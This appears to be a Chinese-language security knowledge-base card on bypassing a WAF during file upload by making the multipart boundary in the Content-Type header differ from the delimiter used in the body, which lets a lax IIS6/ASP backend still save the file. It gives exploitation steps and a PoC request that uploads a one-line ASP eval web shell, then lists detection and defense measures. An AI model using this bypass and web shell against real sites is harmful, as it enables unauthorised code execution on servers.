---
id: web-generic-file-upload-boundary-header-body-mismatch-waf-bypass
title: multipart boundary 头体不一致绕过 WAF：Content-Type 声明的 boundary 与正文分隔符不同，WAF 判数据无意义而 IIS6/ASP 仍解析
type: scenario
domain: web
path: web/generic/file-upload
technique: multipart-boundary-header-body-mismatch-waf-bypass
tags:
- web
- file-upload
- waf-bypass
- multipart
- boundary
- parser-differential
- iis
- asp
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1531
  verified_at: '2026-12-22T12:55:34+08:00'
  notes: 已对照原文核对：两段 boundary 不一致使 WAF 认为数据无意义而容器不严格校验的原文判断及 Win2k3 + IIS6.0 + ASP 环境与卡片一致；PoC 为按原文文字构造的示例（原文该节仅以截图展示、外链图未本地化无法核对截图）；边界表述已修正为原文以截图展示构造；未设 affected_versions（原文无版本声明）。
url: /docs/web/generic/file-upload/web-generic-file-upload-boundary-header-body-mismatch-waf-bypass/
draft: false
kb_aliases:
- boundary 不一致绕过
- 两段 boundary 不一致
- Boundary 边界不一致
- multipart boundary 头体不一致
- boundary 头体不一致绕 WAF
---

## 一句话结论

multipart 请求的 boundary 声明在 Content-Type 头里、正文分隔符却用另一串：WAF 按 Content-Type 的 boundary 切分正文失败、认为数据无意义而放行，而解析不严谨的容器（原文环境 Win2k3 + IIS6.0 + ASP）仍能从正文里解析出文件，恶意脚本得以落盘。

## 原理

- multipart 解析依赖 boundary：头里 `Content-Type: multipart/form-data; boundary=X`，正文每段以 `--X` 分隔。
- WAF 通常以头里的 boundary 为准切分 part 再做 filename/内容检测；当正文里实际使用的分隔符是另一个 boundary 时，WAF 切不出任何 part，把整段数据当作无意义内容跳过检测。
- 容器侧并非都严格按 RFC 校验：原文实测 Win2k3 + IIS6.0 + ASP 环境下，容器对头与正文 boundary 不一致并不报错，仍能解析出上传文件并落盘。
- 原文在「每次上传 boundary 一致」的正常包基础上，构造头与正文两段 boundary 不一致的请求；原文判断是「两段 Boundary 不一致使得 WAF 认为这段数据是无意义的，可是容器并没有那么严谨」。

## 触发条件

- 上传点为 multipart/form-data，前置 WAF 按 Content-Type 的 boundary 解析并检测；
- 后端/上传组件对 boundary 一致性校验不严，仍能解析正文里的分段（原文环境 Win2k3 + IIS6.0 + ASP）；
- 攻击者可用 Burp 直接改包。

## 利用步骤

1. 正常上传确认被 WAF 拦截。
2. 把 Content-Type 头里的 boundary 参数改成与正文分隔符不同的值（正文保持原 boundary 不变）。
3. 发送请求：WAF 因切不出 part 不做文件检测；若容器宽松解析则文件落盘。
4. 访问落盘脚本确认执行。

## PoC

```http
POST /upload.asp HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=---------------------------AAAA

-----------------------------BBBB
Content-Disposition: form-data; name="file1"; filename="shell.asp"
Content-Type: application/octet-stream

<%eval request("a")%>
-----------------------------BBBB--
```

## 变体与关联

- 变体：也可以反向操作（正文用头里的 boundary，头里换另一个），效果取决于 WAF 与容器各自以哪一侧为准；
- 关联：[[web-generic-file-upload-xuanwudun-multipart-boundary-whitespace-bypass]]（boundary 参数空白畸变导致 WAF 解析失败，同属 boundary 解析差异）；[[web-generic-file-upload-safeline-multipart-filename-parser-differential]]（Content-Disposition 畸形 filename 的解析差异）；[[web-generic-file-upload-dotnet-multipart-parser-differential-waf-bypass]]（Content-Type 用逗号/空白分隔 boundary 的解析差异）；
- 边界：现代 WAF 若同时尝试用正文中的 `--` 行推断 boundary，或容器严格校验 boundary 一致性，则该法失效；原文以截图展示该构造（外链图未本地化，无文字细节），环境相关，置信度低。

## 检测与防御

- WAF 解析 multipart 时，若按头里的 boundary 切分失败，应按正文 `--` 分隔行回退推断并直接告警，而不是放行；
- 后端/上传组件严格校验 Content-Type 中的 boundary 与正文分隔符一致，不一致直接拒绝；
- 记录 boundary 头体不一致的异常上传请求。
